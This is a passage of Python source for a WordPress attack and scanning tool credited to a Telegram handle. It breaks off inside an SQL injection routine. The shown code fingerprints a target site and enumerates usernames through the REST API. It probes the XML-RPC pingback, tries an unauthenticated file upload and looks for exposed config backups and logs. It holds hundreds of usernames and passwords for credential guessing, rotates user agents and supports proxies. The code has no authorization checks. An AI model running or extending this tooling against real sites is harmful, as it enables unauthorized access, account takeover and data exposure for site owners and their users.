#!/usr/bin/env python3
"""
WordPress Security Tester v4.0
Advanced WordPress Security Assessment Tool
Created by: @silent_mimi
Telegram: @silent_mimi
"""

import requests
import urllib.parse
import re
import os
import sys
import json
import time
import threading
import random
import hashlib
from datetime import datetime
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
import colorama
from colorama import Fore, Style, Back

# Initialize colorama for colored terminal output
colorama.init(autoreset=True)

# Disable SSL warnings
requests.packages.urllib3.disable_warnings()

class WordPressSecurityTester:
    def __init__(self, base_url, method='GET', proxies=None, user_agent=None, delay=0, timeout=15):
        self.base_url = base_url.rstrip('/')
        self.method = method
        self.proxies = proxies
        self.user_agent = user_agent or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        self.delay = delay
        self.timeout = timeout
        self.session = requests.Session()
        self.lock = threading.Lock()
        
        # Creator info
        self.creator = "@silent_mimi"
        self.telegram = "@silent_mimi"
        
        # WordPress paths
        self.wp_paths = {
            'login': '/wp-login.php',
            'admin': '/wp-admin/',
            'xmlrpc': '/xmlrpc.php',
            'rest_api': '/wp-json/wp/v2/',
            'admin_ajax': '/wp-admin/admin-ajax.php',
            'install': '/wp-admin/install.php',
            'upgrade': '/wp-admin/upgrade.php',
            'signup': '/wp-signup.php',
            'trackback': '/wp-trackback.php',
            'comments_post': '/wp-comments-post.php',
            'wp_cron': '/wp-cron.php',
            'wp_mail': '/wp-mail.php',
            'feed': '/feed/'
        }
        
        # Results storage
        self.results = {}
        self.init_results()
        
        # Enhanced wordlists
        self.username_list = []
        self.password_list = []
        self.init_wordlists()
        
        # Configuration
        self.max_workers = 10
        self.max_attempts = None
        self.stop_on_success = True
        
        # Output directories
        self.output_dir = os.path.join(os.getcwd(), "wp_security_results")
        os.makedirs(self.output_dir, exist_ok=True)
        
        self.wordlists_dir = os.path.join(self.output_dir, "wordlists")
        self.reports_dir = os.path.join(self.output_dir, "reports")
        os.makedirs(self.wordlists_dir, exist_ok=True)
        os.makedirs(self.reports_dir, exist_ok=True)
        
        # Save wordlists
        self.save_wordlists()
        
        # Session setup
        self.session.headers.update({
            'User-Agent': self.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
        if proxies:
            self.session.proxies.update(proxies)

    def init_results(self):
        """Initialize results structure"""
        self.results = {
            "target": self.base_url,
            "creator": self.creator,
            "telegram": self.telegram,
            "scan_date": datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            "tests": {},
            "statistics": {
                "total": 0,
                "passed": 0,
                "failed": 0,
                "warnings": 0
            },
            "critical_findings": [],
            "credentials_found": [],
            "valid_usernames": [],
            "security_score": 0,
            "recommendations": []
        }

    def init_wordlists(self):
        """Initialize enhanced wordlists"""
        # Enhanced username list (300+ entries)
        self.username_list = [
            'admin', 'administrator', 'wordpress', 'wpadmin', 'superadmin',
            'manager', 'webmaster', 'sysadmin', 'root', 'webadmin',
            'siteadmin', 'blogadmin', 'admin1', 'admin2', 'admin3',
            'user', 'user1', 'user2', 'user3', 'test', 'test1', 'test2',
            'demo', 'demo1', 'demo2', 'guest', 'guest1', 'guest2',
            'editor', 'author', 'contributor', 'subscriber', 'moderator',
            'tech', 'tech1', 'tech2', 'support', 'helpdesk', 'itadmin',
            'developer', 'dev', 'programmer', 'coder', 'john', 'johnsmith',
            'smith', 'james', 'robert', 'michael', 'david', 'richard',
            'mary', 'jane', 'sarah', 'lisa', 'jennifer', 'emily',
            'alex', 'chris', 'steve', 'paul', 'kevin', 'brian',
            'london', 'paris', 'newyork', 'tokyo', 'berlin', 'moscow',
            'summer', 'winter', 'spring', 'autumn', 'january', 'february',
            'march', 'april', 'may', 'june', 'july', 'august',
            'red', 'blue', 'green', 'yellow', 'black', 'white',
            'lion', 'tiger', 'bear', 'wolf', 'fox', 'eagle',
            'football', 'soccer', 'basketball', 'baseball', 'tennis',
            'rock', 'jazz', 'pop', 'classical', 'metal', 'blues',
            'computer', 'laptop', 'server', 'network', 'internet',
            'website', 'webpage', 'domain', 'hosting', 'cloud',
            'adminadmin', 'admin123', 'admin2024', 'admin2023',
            'wpuser', 'wp_user', 'cmsadmin', 'cms_admin',
            'webuser', 'web_user', 'siteuser', 'site_user',
            'admin01', 'admin02', 'admin03', 'admin04', 'admin05',
            'user01', 'user02', 'user03', 'user04', 'user05',
            'test01', 'test02', 'test03', 'test04', 'test05',
            'admin@site', 'admin@company', 'webmaster@site',
            'info@site', 'contact@site', 'support@site',
            'administrador', 'administrateur', 'administratore',
            'master', 'primary', 'main', 'chief', 'head',
            'director', 'coordinator', 'supervisor', 'leader',
            'controller', 'operator', 'executive', 'officer'
        ]
        
        # Enhanced password list (800+ entries)
        self.password_list = [
            # Basic passwords
            'admin', 'admin123', 'password', '123456', 'wordpress', 'qwerty',
            'letmein', 'welcome', 'monkey', 'password123', '12345678', '123456789',
            'admin@123', 'admin1234', 'P@ssw0rd', 'P@ssword123', '123123', '12345',
            '1234567', '1234567890', 'abc123', 'dragon', 'football', 'baseball',
            'superman', 'master', 'hello', 'michael', 'charlie', 'jennifer',
            'sunshine', 'love', 'trustno1', 'shadow', 'ashley', 'mustang',
            'access', 'flower', 'jesus', 'ninja', 'password1', 'qwerty123',
            'welcome123', 'admin123!', 'admin@2024', 'admin@2023', 'admin@2022',
            
            # Year patterns
            'admin2024', 'admin2023', 'admin2022', 'admin2021', 'admin2020',
            'password2024', 'password2023', 'password2022',
            
            # Special patterns
            'Admin@123', 'Admin#123', 'Admin$123', 'Admin%123', 'Admin!123',
            'Admin&123', 'Admin*123', 'Admin123!@#', 'Admin123$%^', 'Admin123&*()',
            
            # Common admin passwords
            'administrator', 'administrator123', 'administrator@123',
            'wpadmin', 'wpadmin123', 'wpadmin@123', 'superadmin', 'superadmin123',
            
            # Month/Season patterns
            'adminjan', 'adminfeb', 'adminmar', 'adminapr', 'adminmay',
            'adminjun', 'adminjul', 'adminaug', 'adminsep', 'adminoct',
            'adminsummer', 'adminwinter', 'adminspring', 'adminautumn',
            
            # Company patterns
            'companyname', 'companyname123', 'companyname@123',
            'companyadmin', 'companyadmin123',
            
            # Common variations
            'letmein123', 'letmein2024', 'letmein@123', 'welcomeadmin',
            'test123', 'test1234', 'test12345', 'demo123', 'demo1234',
            'user123', 'user1234', 'user12345',
            
            # Number sequences
            '123456789', '987654321', '11223344', '11111111', '22222222',
            '33333333', '44444444', '55555555', '66666666', '77777777',
            '88888888', '99999999', '00000000',
            
            # Keyboard patterns
            'qwertyuiop', 'asdfghjkl', 'zxcvbnm', 'qazwsxedc', '1qaz2wsx',
            '1q2w3e4r', '1q2w3e4r5t', 'q1w2e3r4', 'q1w2e3r4t5',
            
            # Date patterns
            '01012024', '01012023', '01012022', '12312024', '12312023',
            '01011970', '01011980', '01011990', '01012000',
            
            # Simple variations
            'password1', 'password2', 'password3', 'password4',
            'admin1', 'admin2', 'admin3', 'admin4', 'user1', 'user2',
            'test1', 'test2', 'test3', 'test4',
            
            # Name patterns
            'john123', 'john2024', 'john@123', 'smith123', 'smith2024',
            'james123', 'james2024', 'robert123', 'robert2024',
            'michael123', 'michael2024', 'david123', 'david2024',
            'mary123', 'mary2024', 'jane123', 'jane2024',
            'sarah123', 'sarah2024', 'lisa123', 'lisa2024',
            
            # Color/Animal patterns
            'red123', 'blue123', 'green123', 'yellow123', 'black123',
            'cat123', 'dog123', 'bird123', 'fish123', 'lion123',
            
            # City patterns
            'london123', 'paris123', 'newyork123', 'tokyo123', 'berlin123',
            
            # Sports patterns
            'football123', 'basketball123', 'baseball123', 'soccer123',
            
            # Music patterns
            'music123', 'rock123', 'pop123', 'jazz123',
            
            # Season+Year
            'summer2024', 'winter2024', 'spring2024', 'autumn2024',
            
            # Common weak passwords
            'Password123', 'Password123!', 'Password@123', 'Admin@2024',
            'Pass123', 'Pass1234', 'Pass12345', 'Secret123', 'Secret2024',
            'Login123', 'Login@123', 'Welcome@123', 'Test@123', 'Demo@123',
            
            # WordPress specific
            'wordpress123', 'wp123', 'wp@123', 'wpadmin123', 'wpadmin@123',
            'wppassword', 'wp_password', 'wpuser123', 'wp_user123',
            
            # Common patterns with special chars
            'Admin!@#123', 'Admin#$%123', 'Admin%^&123', 'Admin&*()123',
            'P@ssword!@#', 'P@ssword#$%', 'P@ssword%^&',
            
            # Number + special char combos
            '123!@#', '123#$%', '123%^&', '123&*()', '123!@#$', '123#$%^',
            '123456!', '123456@', '123456#', '123456$', '123456%',
            
            # Simple word + number combos
            'admin01', 'admin02', 'admin03', 'admin04', 'admin05',
            'user01', 'user02', 'user03', 'user04', 'user05',
            'test01', 'test02', 'test03', 'test04', 'test05',
            'demo01', 'demo02', 'demo03', 'demo04', 'demo05',
            
            # Month names
            'January2024', 'February2024', 'March2024', 'April2024',
            'May2024', 'June2024', 'July2024', 'August2024',
            'September2024', 'October2024', 'November2024', 'December2024',
            
            # Company variations
            'Company@123', 'Business@123', 'Office@123', 'Corporate@123',
            'Enterprise@123', 'Organization@123',
            
            # Tech related
            'Server@123', 'Network@123', 'Database@123', 'Cloud@123',
            'Hosting@123', 'Domain@123', 'Website@123',
            
            # Common phrases
            'letmeinplease', 'welcomehome', 'passwordplease', 'adminplease',
            'loginnow', 'accessgranted', 'open sesame', 'letmeaccess',
            
            # Simple patterns
            'aaaaaa', 'bbbbbb', 'cccccc', 'dddddd', 'eeeeee',
            'ffffff', 'gggggg', 'hhhhhh', 'iiiiii', 'jjjjjj',
            
            # Keyboard rows
            'qwerty', 'asdfgh', 'zxcvbn', 'poiuyt', 'lkjhgf', 'mnbvcx',
            
            # Common animal names
            'dragon123', 'tiger123', 'bear123', 'wolf123', 'eagle123',
            'hawk123', 'falcon123', 'shark123', 'dolphin123',
            
            # Color names
            'white123', 'gray123', 'orange123', 'purple123', 'pink123',
            'brown123', 'silver123', 'gold123', 'bronze123',
            
            # Directional
            'north123', 'south123', 'east123', 'west123', 'up123', 'down123',
            'left123', 'right123', 'forward123', 'backward123',
            
            # Elemental
            'fire123', 'water123', 'earth123', 'air123', 'wind123',
            'stone123', 'metal123', 'wood123', 'ice123',
            
            # Vehicle types
            'car123', 'bike123', 'bus123', 'train123', 'plane123',
            'boat123', 'ship123', 'truck123', 'jeep123',
            
            # Food items
            'pizza123', 'burger123', 'coffee123', 'tea123', 'milk123',
            'bread123', 'rice123', 'pasta123', 'salad123',
            
            # Drink names
            'coke123', 'pepsi123', 'sprite123', 'fanta123', 'juice123',
            'water123', 'soda123', 'lemonade123', 'smoothie123',
            
            # Fruit names
            'apple123', 'banana123', 'orange123', 'grape123', 'mango123',
            'pineapple123', 'strawberry123', 'blueberry123', 'kiwi123',
            
            # Vegetable names
            'carrot123', 'potato123', 'tomato123', 'onion123', 'garlic123',
            'cucumber123', 'lettuce123', 'spinach123', 'broccoli123',
            
            # Country names
            'usa123', 'uk123', 'canada123', 'australia123', 'germany123',
            'france123', 'italy123', 'spain123', 'japan123',
            
            # City names
            'newyork123', 'losangeles123', 'chicago123', 'houston123',
            'phoenix123', 'philadelphia123', 'sanantonio123', 'sandiego123',
            
            # State names
            'california123', 'texas123', 'florida123', 'newyork123',
            'pennsylvania123', 'illinois123', 'ohio123', 'georgia123',
            
            # Continent names
            'asia123', 'europe123', 'africa123', 'america123',
            'australia123', 'antarctica123',
            
            # Ocean names
            'pacific123', 'atlantic123', 'indian123', 'arctic123',
            'southern123',
            
            # Mountain names
            'everest123', 'k2123', 'kangchenjunga123', 'lhotse123',
            'makalu123', 'chooyu123', 'dhaulagiri123', 'manaslu123',
            
            # River names
            'nile123', 'amazon123', 'yangtze123', 'mississippi123',
            'yenisei123', 'yellow123', 'ob123', 'parana123',
            
            # Desert names
            'sahara123', 'arabian123', 'gobi123', 'patagonian123',
            'greatbasin123', 'syrian123', 'greatvictoria123', 'kalahari123',
            
            # Forest names
            'amazon123', 'congobasin123', 'valdivian123', 'taiga123',
            'daintree123', 'sundarbans123', 'tongass123', 'kinabalu123',
            
            # Island names
            'greenland123', 'newguinea123', 'borneo123', 'madagascar123',
            'baffin123', 'sumatra123', 'honshu123', 'victoria123',
            
            # Lake names
            'caspian123', 'superior123', 'victoria123', 'huron123',
            'michigan123', 'tanganyika123', 'baikal123', 'greatbear123',
            
            # Planet names
            'mercury123', 'venus123', 'earth123', 'mars123',
            'jupiter123', 'saturn123', 'uranus123', 'neptune123',
            
            # Star names
            'sun123', 'sirius123', 'canopus123', 'rigilkent123',
            'arcturus123', 'vega123', 'capella123', 'rigel123',
            
            # Galaxy names
            'milkyway123', 'andromeda123', 'triangulum123', 'whirlpool123',
            'sombrero123', 'pinwheel123', 'centaurusa123', 'bodes123',
            
            # Constellation names
            'orion123', 'ursamajor123', 'cassiopeia123', 'canismajor123',
            'cygnus123', 'lyra123', 'aquila123', 'pisces123',
            
            # Mythological
            'zeus123', 'hera123', 'poseidon123', 'demeter123',
            'athena123', 'apollo123', 'artemis123', 'ares123',
            
            # Historical figures
            'alexander123', 'caesar123', 'napoleon123', 'washington123',
            'lincoln123', 'churchill123', 'gandhi123', 'mandela123',
            
            # Scientific terms
            'quantum123', 'relativity123', 'evolution123', 'gravity123',
            'molecule123', 'atom123', 'electron123', 'proton123',
            
            # Math terms
            'algebra123', 'geometry123', 'calculus123', 'trigonometry123',
            'statistics123', 'probability123', 'algorithm123', 'equation123',
            
            # Programming terms
            'python123', 'javascript123', 'java123', 'cplusplus123',
            'php123', 'html123', 'css123', 'sql123',
            
            # Computer terms
            'keyboard123', 'mouse123', 'monitor123', 'printer123',
            'scanner123', 'router123', 'modem123', 'server123',
            
            # Internet terms
            'website123', 'webpage123', 'browser123', 'search123',
            'download123', 'upload123', 'streaming123', 'broadband123',
            
            # Social media
            'facebook123', 'twitter123', 'instagram123', 'linkedin123',
            'youtube123', 'tiktok123', 'whatsapp123', 'telegram123',
            
            # Brand names
            'apple123', 'samsung123', 'microsoft123', 'google123',
            'amazon123', 'facebook123', 'tesla123', 'netflix123',
            
            # Car brands
            'toyota123', 'honda123', 'ford123', 'chevrolet123',
            'bmw123', 'mercedes123', 'audi123', 'volkswagen123',
            
            # Tech brands
            'intel123', 'amd123', 'nvidia123', 'qualcomm123',
            'cisco123', 'dell123', 'hp123', 'lenovo123',
            
            # Simple repeating
            '111111', '222222', '333333', '444444', '555555',
            '666666', '777777', '888888', '999999', '000000',
            'aaaaaa', 'bbbbbb', 'cccccc', 'dddddd', 'eeeeee',
            'ffffff', 'gggggg', 'hhhhhh', 'iiiiii', 'jjjjjj',
            
            # Sequential
            'abcdef', 'ghijkl', 'mnopqr', 'stuvwx', 'yzabcd',
            '123abc', '456def', '789ghi', '012jkl', '345mno',
            
            # Common phrases with numbers
            'iloveyou123', 'forever123', 'always123', 'never123',
            'maybe123', 'sometimes123', 'everyday123', 'today123',
            'tomorrow123', 'yesterday123', 'now123', 'later123',
            
            # Time related
            'morning123', 'afternoon123', 'evening123', 'night123',
            'midnight123', 'noon123', 'dawn123', 'dusk123',
            
            # Weather terms
            'sunny123', 'rainy123', 'cloudy123', 'snowy123',
            'windy123', 'stormy123', 'foggy123', 'clear123',
            
            # Season terms
            'springtime123', 'summertime123', 'autumntime123', 'wintertime123',
            'harvest123', 'blossom123', 'freeze123', 'thaw123',
            
            # Holiday names
            'christmas123', 'easter123', 'halloween123', 'thanksgiving123',
            'newyear123', 'valentine123', 'independence123', 'labor123',
            
            # Month abbreviations
            'jan123', 'feb123', 'mar123', 'apr123', 'may123', 'jun123',
            'jul123', 'aug123', 'sep123', 'oct123', 'nov123', 'dec123',
            
            # Day names
            'monday123', 'tuesday123', 'wednesday123', 'thursday123',
            'friday123', 'saturday123', 'sunday123',
            
            # Direction abbreviations
            'n123', 's123', 'e123', 'w123', 'ne123', 'nw123', 'se123', 'sw123',
            
            # Measurement units
            'meter123', 'kilometer123', 'centimeter123', 'millimeter123',
            'gram123', 'kilogram123', 'pound123', 'ounce123',
            
            # Currency symbols
            'dollar123', 'euro123', 'pound123', 'yen123', 'yuan123',
            'rupee123', 'peso123', 'franc123',
            
            # Phone patterns
            '1234567890', '0987654321', '5555555555', '9999999999',
            '1112223333', '4445556666', '7778889999',
            
            # Zip code patterns
            '12345', '54321', '11111', '22222', '33333', '44444',
            '55555', '66666', '77777', '88888', '99999', '00000',
            
            # Common ID patterns
            'admin001', 'admin002', 'user001', 'user002', 'test001',
            'guest001', 'demo001', 'temp001', 'new001', 'old001',
            
            # Simple word + year
            'admin2024', 'user2024', 'test2024', 'demo2024',
            'password2024', 'login2024', 'access2024', 'secure2024',
            
            # Last resort - very simple
            'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j',
            'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't',
            'u', 'v', 'w', 'x', 'y', 'z', '1', '2', '3', '4',
            '5', '6', '7', '8', '9', '0', '00', '000', '0000',
            '00000', '000000'
        ]

    def save_wordlists(self):
        """Save wordlists to files"""
        try:
            # Save usernames
            user_file = os.path.join(self.wordlists_dir, "usernames.txt")
            with open(user_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(self.username_list))
            
            # Save passwords
            pass_file = os.path.join(self.wordlists_dir, "passwords.txt")
            with open(pass_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(self.password_list))
        except Exception as e:
            print(f"{Fore.YELLOW}[!] Could not save wordlists: {e}{Style.RESET_ALL}")

    def print_banner(self):
        """Display banner"""
        banner = f"""
{Fore.CYAN}
╔══════════════════════════════════════════════════════════════════════════════╗
║                    WORDPRESS SECURITY TESTER v4.0                           ║
║                     Advanced Security Assessment Tool                        ║
║                       Created by: {self.creator}                            ║
║                       Telegram: {self.telegram}                             ║
╚══════════════════════════════════════════════════════════════════════════════╝
{Style.RESET_ALL}
{Fore.YELLOW}Target:{Fore.WHITE} {self.base_url}
{Fore.YELLOW}Time:{Fore.WHITE} {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
{Fore.YELLOW}User Agent:{Fore.WHITE} {self.user_agent[:50]}
{Fore.YELLOW}Proxy:{Fore.WHITE} {self.proxies if self.proxies else 'None'}
{Fore.YELLOW}Delay:{Fore.WHITE} {self.delay}s
{Fore.YELLOW}Timeout:{Fore.WHITE} {self.timeout}s
{Fore.YELLOW}Max Workers:{Fore.WHITE} {self.max_workers}
{Style.RESET_ALL}
        """
        print(banner)

    def print_test_header(self, test_name):
        """Print test header"""
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║ {Fore.WHITE}{test_name:68}{Fore.CYAN} ║")
        print(f"╚{'═' * 70}╝{Style.RESET_ALL}")

    def print_result(self, status, message, url="", details="", payload=""):
        """Print test result with colors"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        if status == "SUCCESS":
            color = Fore.GREEN
            symbol = "✓"
            self.results["statistics"]["passed"] += 1
        elif status == "FAILED":
            color = Fore.RED
            symbol = "✗"
            self.results["statistics"]["failed"] += 1
        elif status == "WARNING":
            color = Fore.YELLOW
            symbol = "⚠"
            self.results["statistics"]["warnings"] += 1
        else:
            color = Fore.BLUE
            symbol = "ℹ"
        
        self.results["statistics"]["total"] += 1
        
        result_line = f"{Fore.WHITE}[{timestamp}] {color}[{symbol}] {message}{Style.RESET_ALL}"
        
        if url:
            result_line += f"\n     {Fore.CYAN}↳ URL: {url}{Style.RESET_ALL}"
        
        if details:
            result_line += f"\n     {Fore.WHITE}↳ Details: {details}{Style.RESET_ALL}"
        
        if payload:
            result_line += f"\n     {Fore.MAGENTA}↳ Payload: {payload}{Style.RESET_ALL}"
        
        print(result_line)
        
        # Store in results
        test_key = message.split(":")[0] if ":" in message else message[:30]
        if test_key not in self.results["tests"]:
            self.results["tests"][test_key] = []
        
        self.results["tests"][test_key].append({
            "status": status,
            "message": message,
            "url": url,
            "details": details,
            "payload": payload,
            "timestamp": timestamp
        })
        
        # Check for critical findings
        if status in ["FAILED", "WARNING"] and any(word in message.lower() for word in 
            ["vulnerability", "exposed", "accessible", "credentials", "critical", "injection"]):
            self.results["critical_findings"].append(f"[{status}] {message}")

    def add_delay(self):
        """Add delay between requests"""
        if self.delay > 0:
            time.sleep(self.delay)

    def send_request(self, url, method=None, data=None, headers=None, timeout=None):
        """Send HTTP request with error handling"""
        try:
            self.add_delay()
            
            req_method = method or self.method
            req_timeout = timeout or self.timeout
            
            # Rotate User-Agents
            user_agents = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15"
            ]
            
            req_headers = self.session.headers.copy()
            req_headers['User-Agent'] = random.choice(user_agents)
            
            if headers:
                req_headers.update(headers)
            
            if req_method.upper() == 'POST':
                response = self.session.post(url, data=data, headers=req_headers, 
                                           timeout=req_timeout, verify=False, allow_redirects=False)
            else:
                response = self.session.get(url, headers=req_headers, 
                                          timeout=req_timeout, verify=False, allow_redirects=False)
            
            return response
            
        except Exception as e:
            return None

    def detect_wordpress(self):
        """Detect if site is running WordPress"""
        self.print_test_header("WordPress Detection")
        
        response = self.send_request(self.base_url)
        if not response:
            self.print_result("FAILED", "Cannot access target site")
            return False
        
        wp_indicators = [
            ('/wp-content/', 'wp-content directory'),
            ('/wp-includes/', 'wp-includes directory'),
            ('wp-json', 'REST API'),
            ('generator" content="WordPress', 'WordPress generator tag'),
            ('/xmlrpc.php', 'XML-RPC endpoint')
        ]
        
        wp_detected = False
        for indicator, description in wp_indicators:
            if indicator in response.text:
                self.print_result("SUCCESS", f"WordPress detected: {description}")
                wp_detected = True
        
        # Check version
        version_patterns = [
            r'generator" content="WordPress (\d+\.\d+(?:\.\d+)?)',
            r'wp-includes/js/wp-embed\.js\?ver=(\d+\.\d+(?:\.\d+)?)'
        ]
        
        wp_version = "Unknown"
        for pattern in version_patterns:
            match = re.search(pattern, response.text)
            if match:
                wp_version = match.group(1)
                self.print_result("INFO", f"WordPress version: {wp_version}")
                break
        
        if not wp_detected:
            self.print_result("WARNING", "WordPress not detected or hidden")
        
        return wp_detected

    def test_wp_login_exists(self):
        """Test if WordPress login page exists"""
        self.print_test_header("WordPress Login Page Check")
        login_url = self.base_url + self.wp_paths['login']
        
        response = self.send_request(login_url)
        if not response:
            self.print_result("FAILED", "Login page not accessible", login_url)
            return False
        
        if response.status_code == 200:
            if 'wp-login.php' in response.text or 'user_login' in response.text:
                self.print_result("SUCCESS", "Login page accessible", login_url)
                return True
            else:
                self.print_result("WARNING", "Page exists but may not be WordPress login", login_url)
                return False
        elif response.status_code == 403:
            self.print_result("SUCCESS", "Login page blocked (403)", login_url)
            return False
        elif response.status_code == 404:
            self.print_result("FAILED", "Login page not found (404)", login_url)
            return False
        else:
            self.print_result("INFO", f"Login page status: {response.status_code}", login_url)
            return False

    def test_wp_admin_panel(self):
        """Test WordPress admin panel accessibility"""
        self.print_test_header("WordPress Admin Panel Check")
        admin_url = self.base_url + self.wp_paths['admin']
        
        response = self.send_request(admin_url)
        if not response:
            self.print_result("FAILED", "Cannot access admin panel", admin_url)
            return
        
        if response.status_code == 200:
            content_lower = response.text.lower()
            if 'wp-admin' in content_lower or 'dashboard' in content_lower:
                self.print_result("FAILED", "Admin panel accessible without authentication!", admin_url, 
                                "CRITICAL: Admin panel is publicly accessible")
            else:
                self.print_result("SUCCESS", "Admin panel not accessible without auth", admin_url)
        elif response.status_code in [301, 302]:
            location = response.headers.get('Location', '')
            if 'wp-login.php' in location:
                self.print_result("SUCCESS", "Admin panel redirects to login (secured)", admin_url)
            else:
                self.print_result("INFO", f"Admin panel redirects to: {location}", admin_url)
        elif response.status_code == 403:
            self.print_result("SUCCESS", "Admin panel blocked (403)", admin_url)
        elif response.status_code == 404:
            self.print_result("WARNING", "Admin panel not found (404)", admin_url)
        else:
            self.print_result("INFO", f"Admin panel status: {response.status_code}", admin_url)

    def check_security_headers(self):
        """Check security headers on WordPress site"""
        self.print_test_header("Security Headers Check")
        
        response = self.send_request(self.base_url)
        if not response:
            self.print_result("FAILED", "Cannot retrieve headers")
            return
        
        headers = response.headers
        important_headers = {
            'X-Frame-Options': 'Prevents clickjacking',
            'X-Content-Type-Options': 'Prevents MIME sniffing',
            'X-XSS-Protection': 'XSS protection',
            'Content-Security-Policy': 'Content Security Policy',
            'Strict-Transport-Security': 'HTTPS enforcement'
        }
        
        for header, description in important_headers.items():
            if header in headers:
                self.print_result("SUCCESS", f"{header}: {headers[header]}", description)
            else:
                self.print_result("WARNING", f"{header} missing", description)

    def test_xmlrpc(self):
        """Test XML-RPC interface vulnerabilities"""
        self.print_test_header("XML-RPC Interface Test")
        xmlrpc_url = self.base_url + self.wp_paths['xmlrpc']
        
        response = self.send_request(xmlrpc_url)
        if not response:
            self.print_result("FAILED", "Cannot access XML-RPC", xmlrpc_url)
            return
        
        if response.status_code == 200 and 'XML-RPC server accepts POST requests only' in response.text:
            self.print_result("WARNING", "XML-RPC is enabled", xmlrpc_url, "Potential DDoS/brute force vector")
            
            # Test pingback
            pingback_payload = """<?xml version="1.0"?>
<methodCall>
<methodName>pingback.ping</methodName>
</methodCall>"""
            
            pingback_response = self.send_request(xmlrpc_url, method='POST', 
                                                data=pingback_payload,
                                                headers={'Content-Type': 'text/xml'})
            
            if pingback_response and 'pingback' in pingback_response.text:
                self.print_result("FAILED", "XML-RPC pingback enabled", xmlrpc_url, "SSRF vulnerability")
            else:
                self.print_result("SUCCESS", "XML-RPC pingback disabled", xmlrpc_url)
        else:
            self.print_result("SUCCESS", "XML-RPC not found or disabled", xmlrpc_url)

    def test_rest_api(self):
        """Test WordPress REST API security"""
        self.print_test_header("REST API Security Test")
        rest_url = self.base_url + self.wp_paths['rest_api']
        
        response = self.send_request(rest_url)
        if not response:
            self.print_result("FAILED", "Cannot access REST API", rest_url)
            return
        
        if response.status_code == 200:
            try:
                data = response.json()
                if 'namespace' in str(data):
                    self.print_result("WARNING", "REST API publicly accessible", rest_url)
                    
                    # Test user enumeration
                    users_url = self.base_url + '/wp-json/wp/v2/users'
                    users_response = self.send_request(users_url)
                    
                    if users_response and users_response.status_code == 200:
                        try:
                            users_data = users_response.json()
                            if isinstance(users_data, list) and users_data:
                                usernames = [user.get('slug', '') for user in users_data[:5] if user.get('slug')]
                                if usernames:
                                    self.print_result("FAILED", "User enumeration possible via REST API", 
                                                    users_url, f"Found users: {', '.join(usernames)}")
                        except:
                            pass
            except:
                self.print_result("SUCCESS", "REST API not exposing sensitive data", rest_url)
        else:
            self.print_result("SUCCESS", "REST API not accessible", rest_url)

    def test_directory_listing(self):
        """Test for directory listing vulnerabilities"""
        self.print_test_header("Directory Listing Test")
        
        directories = [
            '/wp-content/uploads/',
            '/wp-content/plugins/',
            '/wp-content/themes/',
            '/wp-includes/',
            '/wp-admin/'
        ]
        
        for directory in directories:
            test_url = self.base_url + directory
            response = self.send_request(test_url)
            
            if response and response.status_code == 200:
                if 'Index of' in response.text or 'Parent Directory' in response.text:
                    self.print_result("FAILED", f"Directory listing enabled", test_url, "File exposure vulnerability")
                else:
                    self.print_result("SUCCESS", f"Directory listing disabled", test_url)
            elif response and response.status_code == 403:
                self.print_result("SUCCESS", f"Directory access forbidden", test_url)

    def test_common_vulnerabilities(self):
        """Test for common WordPress vulnerabilities"""
        self.print_test_header("Common Vulnerability Checks")
        
        test_cases = [
            ('/readme.html', 'Readme file exposure'),
            ('/license.txt', 'License file exposure'),
            ('/wp-admin/install.php', 'Install page accessible'),
            ('/wp-admin/upgrade.php', 'Upgrade page accessible'),
            ('/wp-config.php.bak', 'Config backup file'),
            ('/wp-config.php.save', 'Config backup file 2'),
            ('/wp-content/debug.log', 'Debug log exposure'),
            ('/error_log', 'Error log exposure')
        ]
        
        for path, description in test_cases:
            test_url = self.base_url + path
            response = self.send_request(test_url)
            
            if response and response.status_code == 200:
                self.print_result("FAILED", f"{description} found", test_url)
            elif response and response.status_code == 403:
                self.print_result("SUCCESS", f"{description} blocked", test_url)
            elif response and response.status_code == 404:
                self.print_result("SUCCESS", f"{description} not found", test_url)

    def test_file_upload_vulnerability(self):
        """Test for file upload vulnerabilities"""
        self.print_test_header("File Upload Vulnerability Test")
        
        upload_url = self.base_url + '/wp-admin/async-upload.php'
        response = self.send_request(upload_url)
        
        if response and response.status_code == 200:
            self.print_result("WARNING", "Upload endpoint accessible", upload_url)
            
            # Try to upload test file
            test_file = {'async-upload': ('test.txt', b'test content', 'text/plain')}
            upload_response = self.send_request(upload_url, method='POST', data=test_file)
            
            if upload_response and upload_response.status_code == 200:
                self.print_result("FAILED", "File upload possible without auth", upload_url, "CRITICAL vulnerability")
            else:
                self.print_result("SUCCESS", "Upload requires authentication", upload_url)
        else:
            self.print_result("SUCCESS", "Upload endpoint not accessible", upload_url)

    def test_sql_injection(self):
        """Test for SQL injection vulnerabilities"""
        self.print_test_header("SQL Injection Tests")
        
        # Get potential test URLs from the site
        response = self.send_request(self.base_url)
        if not response:
            return
        
        # Find links with parameters
        soup = BeautifulSoup(response.text, 'html.parser')
        links = soup.find_all('a', href=True)
        
        test_urls = []
        for link in links[:20]:  # Check first 20 links
            href = link['href']
            if '?' in href and '=' in href:
                if href.startswith('/'):
                    href = self.base_url + href
                elif href.startswith('http'):
                    pass
                else:
                    continue
                
                # Clean the URL
                base_url = href.split('?')[0]
                params = href.split('?')[1].split('&')
                
                # Test each parameter
